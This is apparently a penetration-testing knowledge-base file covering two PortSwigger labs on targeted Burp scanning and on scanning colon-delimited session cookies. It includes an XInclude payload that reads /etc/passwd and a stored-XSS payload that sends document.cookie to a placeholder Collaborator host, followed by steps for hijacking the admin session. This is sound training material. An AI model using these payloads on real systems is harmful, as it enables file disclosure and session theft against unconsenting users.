# Essential Skills

## Sources

- Official lab solution page (full text fetched 2026-11-14): https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-scanning-non-standard-data-structures
- Official lab page (description surfaced via official search result, 2026-11-14): https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-discovering-vulnerabilities-quickly-with-targeted-scanning — the official page states no step-by-step solution is provided for this lab.
- Official learning-materials index (search result, 2026-11-14): https://portswigger.net/web-security/all-materials/detailed — lists the Essential Skills sub-topics: "Obfuscating attacks using encodings", "Using Burp Scanner during manual testing" (scanning a specific request; scanning custom insertion points; scanning non-standard data structures), "Identifying unknown vulnerabilities".
- Community write-ups (secondary, marked as such where used): the XInclude exploitation detail for lab 1 comes from independent write-ups, since the official page provides no solution.

## When and where to test

Essential Skills is methodology, not a vulnerability class. It applies at the start of every engagement and whenever automated tooling misses something manual testing would catch:

- **Triage under time pressure:** when you must find the vulnerability fast, scan surgically instead of crawling the whole site — pick endpoints by intuition (XML parsing, server-side requests, file handling, unusual parameters) and run targeted scans on specific requests.
- **Scanner blind spots:** any input the scanner doesn't natively understand — composite cookie values, encoded/serialized blobs, custom delimiters, nested structures. If the scanner treats a value as one opaque input, it will miss injection points inside it.
- **Unknown vulnerabilities:** unlabelled targets (see mystery-labs.md) where no category hint exists — combine recon, targeted scanning, and manual follow-up.
- **Encoding/obfuscation:** attacks that need to survive filters, WAFs, or parsers via alternate encodings (sub-topic listed in the official materials index; detail not fetched — see Coverage).

Burp Scanner features referenced here (active scan, custom insertion points, Collaborator) require Burp Suite Professional.

## Detection probes

1. **Map first, scan second.** Browse the application through the proxy; review Proxy > HTTP history. Flag requests that parse XML, make server-side requests, handle files, or carry unusual structured values (cookies with delimiters, encoded blobs).
2. **Targeted scan on one request.** Right-click a suspicious request → Do active scan (default configuration, that request only). A full-site scan is slower and may miss the window on time-boxed work.
3. **Read scanner findings as leads, not verdicts.** An "out-of-band resource load" finding means the app can be induced to fetch arbitrary external content — a lead toward XXE/XInclude or SSRF. Confirm manually in Repeater with your own payload.
4. **Inspect structured values for hidden inputs.** Study cookies and parameters: a session cookie like `username:token` (cleartext username + token separated by a colon) suggests the application treats the value as two distinct inputs. Select just one part and use **Scan selected insertion point**.
5. **Allow for Collaborator latency.** Burp polls the Collaborator server every minute by default; out-of-band findings (stored XSS via Collaborator interaction) can take ~1 minute to appear. Use "Poll now" when checking.
6. **Follow up every scanner hit manually.** Send the scanner's proof request to Repeater, understand the injection point, and build your own exploit — the scanner's PoC is a starting point, not the finished proof.

## Test cases

### 1. Discovering vulnerabilities quickly with targeted scanning (Practitioner)

- **Technique taught:** Efficient discovery — use intuition to pick likely-vulnerable endpoints, run a targeted scan on a specific request, then exploit the identified vector manually. The lab has a 10-minute limit, which punishes full-site scanning.
- **Official framing (from the lab page):** The lab contains a vulnerability enabling arbitrary file read; retrieve `/etc/passwd` within 10 minutes. The official page recommends Burp Scanner, warns a whole-site scan may leave too little time, and advises identifying likely-vulnerable endpoints, running a targeted scan on a specific request, and then using your own expertise to exploit the vector. No official step-by-step solution is provided.
- **Steps (methodology per the official page; exploitation detail per independent write-ups, marked secondary):**
  1. Browse the app; identify a request that parses XML or makes server-side requests (write-ups identify `POST /product/stock` with an XML body carrying a `productId` value).
  2. Right-click the request → Do active scan. The scanner reports an out-of-band resource load, indicating the app can be induced to load external resources — a lead toward insecure XML parsing / XInclude.
  3. Send the request to Repeater and replace the XML value with an XInclude payload to read a local file (see Payloads).
  4. Confirm the file contents appear in the response.
- **Key payload:** XInclude include directive inside the XML parameter (secondary source).
- **Signal:** Scanner out-of-band finding on the targeted request; file contents reflected after manual XInclude injection.

### 2. Scanning non-standard data structures (Practitioner)

- **Technique taught:** Scanning custom insertion points inside composite values the scanner would otherwise treat as opaque — here, a session cookie containing two inputs separated by a colon — leading to stored XSS and session hijacking via Burp Collaborator.
- **Steps (from the fetched official solution page):**
  1. Log in; in Proxy > HTTP history find the authenticated request (e.g. `GET /my-account?id=wiener`) carrying the new session cookie.
  2. Study the cookie: cleartext username followed by a token, separated by a colon — the application likely treats the cookie as two distinct inputs.
  3. Select only the first part (the cleartext username), right-click → **Scan selected insertion point** → OK.
  4. In the Dashboard, wait for the scan; after ~1 minute Burp Scanner reports stored XSS, detected via a Burp Collaborator interaction (delay is the default 1-minute Collaborator polling interval).
  5. Open the issue, take the scanner's request from the Request tab, send it to Repeater.
  6. Copy a fresh Collaborator payload (Collaborator tab → Copy to clipboard), view the cookie decoded via the Inspector, and replace the scanner's PoC with an exploit that exfiltrates the victim's cookies — preserving the second part of the cookie (the session ID). Apply changes, send.
  7. In the Collaborator tab, Poll now after ~1 minute; inspect the HTTP interaction — the request path contains the victim (admin) user's cookies.
  8. Swap your session cookie for the admin's (browser DevTools → Application → Cookies), refresh, and access the admin panel.
- **Key payload:** `'"><svg/onload=fetch(`//YOUR-COLLABORATOR-PAYLOAD/${encodeURIComponent(document.cookie)}`)>:YOUR-SESSION-ID` (from the official solution page; preserve the `:session-id` suffix).
- **Signal:** Stored XSS reported via Collaborator interaction; victim cookies arriving in Collaborator HTTP interaction paths.

## Bypass library

Grouped by the obstacle being bypassed:

- **Scanner treats a value as opaque (composite/structured inputs):** Select a sub-portion of the value and use "Scan selected insertion point" — colon-delimited cookies, encoded blobs, serialized structures. The scanner only tests what you point it at.
- **Full-site scan too slow / noisy:** Targeted scan on a single suspicious request (right-click → Do active scan). Intuition-driven endpoint selection beats brute-force coverage under time pressure.
- **Out-of-band confirmation latency:** Collaborator polling is 1 minute by default; wait, then Poll now — a missing finding may just be unpolled.
- **Filters/WAFs on payloads:** Obfuscating attacks using encodings (official sub-topic; techniques not fetched — see Coverage). General principle from the topic listing: alternate encodings can carry a payload past a filter that only recognizes one representation.
- **Unknown vulnerability class (unlabelled target):** Combine recon + targeted scanning + manual follow-up; look up the Academy topic matching whatever the scanner identifies, then exploit manually (official lab-1 advice).

## Payloads

- **XInclude file read (secondary write-ups, lab 1):** an `xi:include` directive with `parse="text"` and `href="file:///etc/passwd"` placed inside the XML parameter, with the `xi` namespace declared (`xmlns:xi="http://www.w3.org/2001/XInclude"`).
- **Stored XSS cookie exfiltration via composite cookie (official lab-2 solution):** `'"><svg/onload=fetch(`//YOUR-COLLABORATOR-PAYLOAD/${encodeURIComponent(document.cookie)}`)>:YOUR-SESSION-ID` — note the preserved `:session-id` second half of the cookie value.
- **Insertion-point selection (no payload string):** highlight only the injectable sub-portion of a cookie/parameter value before invoking "Scan selected insertion point".

## Impact notes

- A targeted-scan lead confirmed manually proves the scanner's finding is real and exploitable — e.g. arbitrary file read via XInclude, or stored XSS via a cookie sub-field leading to admin session hijacking.
- Non-standard-structure testing proves that scanner coverage is only as good as insertion-point selection: a "clean" full scan means little if composite values were never decomposed.
- The methodology generalizes: every other category file in this knowledge base benefits from targeted scanning as the discovery step and manual Repeater follow-up as the proof step.

## Safe-testing notes

- Active scanning only against targets you are authorized to test; Burp Scanner sends large volumes of attack traffic and can create/modify data, trigger emails, and lock accounts.
- Own test accounts only: the cookie-swap/session-hijack proof uses lab-provided accounts; never hijack a real user's session or exfiltrate real cookies.
- No real PII exfiltration: Collaborator exfiltration proofs use test accounts; never route real user data to an external Collaborator server.
- Keep scans bounded: targeted single-request scans by default; full-site scans only with explicit authorization and within agreed rate/volume limits.
- Clean up test artifacts (test accounts, modified data) after proving a finding.

## Coverage

- Labs enumerated: 2 (both Practitioner) — discovering vulnerabilities quickly with targeted scanning; scanning non-standard data structures.
- Pages fetched: official lab-2 solution page (full text, 2026-11-14). Official lab-1 page description obtained via the official search result (no step-by-step solution exists officially); its XInclude exploitation detail is from independent community write-ups and is marked secondary in the test case above.
- Gaps: the "Using Burp Scanner during manual testing" theory sub-pages (scanning a specific request, scanning custom insertion points), the "Obfuscating attacks using encodings" sub-topic, and the "Identifying unknown vulnerabilities" sub-topic were not individually fetched — only their titles from the official materials index are recorded. No content invented for them; the methodology in this file comes from the two lab pages.
